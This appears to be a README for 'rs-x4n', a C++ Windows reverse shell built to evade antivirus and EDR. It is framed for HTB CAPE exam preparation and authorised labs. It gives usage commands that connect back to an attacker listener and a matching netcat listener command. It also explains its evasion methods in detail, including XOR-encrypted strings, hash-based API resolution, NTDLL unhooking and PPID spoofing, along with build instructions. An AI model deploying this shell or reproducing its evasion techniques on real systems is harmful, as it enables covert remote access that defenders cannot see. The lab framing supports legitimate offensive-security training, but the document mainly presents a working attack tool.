# rs-x4n

An AV-evasive Windows reverse shell written in C++, built for HTB CAPE exam preparation and authorized penetration test labs. Connects back to an attacker-controlled listener and spawns an interactive `cmd.exe` or `powershell.exe` session over TCP.

> **Legal Notice:** This tool is intended exclusively for use in legal contexts — CTF competitions, authorized penetration tests, and security lab environments (e.g. Hack The Box, TryHackMe, OSCP/CAPE labs). Do not use this tool against systems you do not own or have explicit written permission to test.

---

## Usage

```
rs-x4n.exe <ip>:<port>          — cmd.exe shell (default)
rs-x4n.exe <ip>:<port> -p       — PowerShell shell
rs-x4n.exe <ip>:<port> -s       — enable PPID spoofing (parent = explorer.exe)
rs-x4n.exe <ip>:<port> -e       — enable NTDLL unhooking
rs-x4n.exe <ip>:<port> -d       — write debug log to rs_debug.log
```

Flags are combinable:
```
rs-x4n.exe 10.10.14.5:4444 -p -s -e
```

### Example — catch with nc-x4n

```
# Attacker
nc-x4n.exe -nlvp 4444

# Target (execute rs-x4n.exe)
rs-x4n.exe 10.10.14.5:4444
```

---

## How it works

The shell connects outbound to the attacker IP:port, spawns a hidden shell process (`cmd.exe` or `powershell.exe`), and bridges stdin/stdout/stderr over the TCP socket using two threads — one forwarding attacker input into the process, the other forwarding process output back to the attacker.

---

## How it differs from a standard reverse shell

Most simple reverse shells (e.g. a plain netcat one-liner or a basic `socket + CreateProcess` binary) are trivially detected by AV and EDRs. `rs-x4n` implements several techniques to reduce the detection surface:

### 1. Compile-time XOR string encryption

All sensitive strings — DLL names (`ws2_32.dll`), process names (`explorer.exe`), system paths — are XOR-encrypted at compile time with key `0x5A` using a constexpr template. No plaintext strings appear in the binary. AV signatures that scan for string artifacts like `"ws2_32.dll"` or `"powershell.exe"` will not find them.

```cpp
static const auto XWsa = XS("ws2_32.dll");   // stored as XOR bytes, decrypted at runtime
std::string wsaName = XWsa.dec();
```

### 2. No socket imports in the IAT (Import Address Table)

Standard reverse shells import `ws2_32.dll` and call `socket`, `connect`, `recv`, `send` directly. These show up clearly in static PE analysis tools (CFF Explorer, pestudio, Detect-It-Easy) as suspicious imports.

`rs-x4n` loads `ws2_32.dll` at runtime via `LoadLibraryA` and resolves **all** socket functions dynamically by their DJB2 hash — no function names ever appear as strings. The IAT contains no Winsock entries at all.

```
Before (typical RS):  IAT → ws2_32.dll → connect, recv, send, ...  ← flagged
After  (rs-x4n):      IAT → nothing      ← clean
```

### 3. PEB walk for kernel32 / ntdll resolution

Instead of calling `GetModuleHandle("kernel32.dll")` (which is itself a monitored API), `rs-x4n` walks the Process Environment Block (PEB → LDR → `InMemoryOrderModuleList`) directly to find loaded modules by DJB2 hash of their name. This avoids calling any module-resolution API that an EDR might hook.

### 4. DJB2 hash-based export resolution

`GetProcAddress("WSAStartup")` is a classic EDR trigger. Instead, `rs-x4n` walks the PE export table of the target DLL manually and resolves functions by comparing their DJB2 hash. No function name strings appear at runtime.

### 5. NTDLL unhooking (`-e` flag)

EDRs inject hooks into the `.text` section of `ntdll.dll` in every new process — typically patching the first bytes of syscall stubs with `jmp` instructions that redirect to the EDR's monitoring code.

With `-e`, `rs-x4n` maps a fresh, unmodified copy of `ntdll.dll` directly from disk, then overwrites the `.text` section of the live (hooked) `ntdll.dll` in memory with the clean bytes. This removes EDR hooks from all NT syscalls for the lifetime of the process.

```
Hooked  ntdll.dll: NtCreateProcess → jmp EDR_hook → actual syscall
Unhooked ntdll.dll: NtCreateProcess → syscall directly
```

### 6. PPID spoofing (`-s` flag)

When a shell spawns `cmd.exe`, the process tree looks like:

```
rs-x4n.exe (suspicious)
  └─ cmd.exe  ← child of suspicious process = flagged
```

With `-s`, `rs-x4n` uses `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` to set `explorer.exe` as the parent of the spawned shell. The process tree becomes:

```
explorer.exe (legitimate)
  └─ cmd.exe  ← child of explorer = looks normal
```

This tricks process-tree-based detection used by many EDRs and SIEMs.

### 7. `cmd.exe` as default (not PowerShell)

PowerShell is heavily instrumented — ScriptBlock Logging, AMSI, module logging. `cmd.exe` has a much smaller monitoring surface and is the safer default. PowerShell is opt-in via `-p`.

---

## Comparison table

| Feature | Typical netcat shell | Typical C++ RS | rs-x4n |
|---------|---------------------|----------------|--------|
| Plaintext strings in binary | yes | yes | no (XOR encrypted) |
| ws2_32 in IAT | yes | yes | no (dynamic load) |
| GetProcAddress visible | — | often | no (hash resolution) |
| EDR hooks active | — | yes | no (NTDLL unhook, -e) |
| Suspicious process tree | — | yes | no (PPID spoof, -s) |
| Runs without PowerShell | — | depends | yes (cmd.exe default) |

---

## Build

**MSVC (recommended — no external linker flags needed):**
```
cl /EHsc /O2 /W3 /std:c++17 rs-x4n.cpp
```

Note: `ws2_32.lib` is intentionally NOT linked — the tool loads it dynamically.

**MinGW:**
```
g++ -o rs-x4n.exe rs-x4n.cpp -std=c++17 -O2 -static
```

With MinGW, `ws2_32` may end up in the import table depending on the linker. MSVC is preferred.

---

## Debug mode (`-d`)

Writing `-d` creates `rs_debug.log` next to the executable with timestamped output of every internal step — socket connection, pipe creation, thread start, PPID spoof result, NTDLL unhook result. Useful for troubleshooting in lab environments.

---

## Listener

Works with any netcat-compatible listener. Recommended: [nc-x4n](https://github.com/x4n-pentest/x4n-nc)

```
nc-x4n.exe -nlvp <port>
```
